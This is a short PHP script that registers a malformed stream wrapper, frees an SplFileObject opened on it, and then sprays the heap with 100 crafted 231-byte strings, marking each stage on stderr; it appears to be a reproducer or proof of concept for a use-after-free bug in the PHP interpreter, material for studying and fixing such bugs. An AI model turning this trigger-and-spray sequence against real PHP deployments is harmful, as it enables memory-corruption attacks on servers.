<?php
error_reporting(0);

class InvalidEofStream {
    public $context;
    public function stream_open($p,$m,$o,&$op):bool{return true;}
    public function stream_eof(){return[];}
    public function stream_stat():array{return[];}
    public function url_stat($p,$f):array|false{return[];}
}
stream_wrapper_register("invalid-eof", InvalidEofStream::class);

$spl = new SplFileObject("invalid-eof://input", "r");
// Mark point before free
fwrite(STDERR, "BEFORE_FREE\n");
$spl = null;
fwrite(STDERR, "AFTER_FREE\n");

$spray = [];
$base = str_repeat("\xBB", 231);
for ($i = 0; $i < 100; $i++) {
    $s = $base;
    $s[0] = chr($i);
    $spray[] = $s;
}
fwrite(STDERR, "AFTER_SPRAY\n");
exit(0);
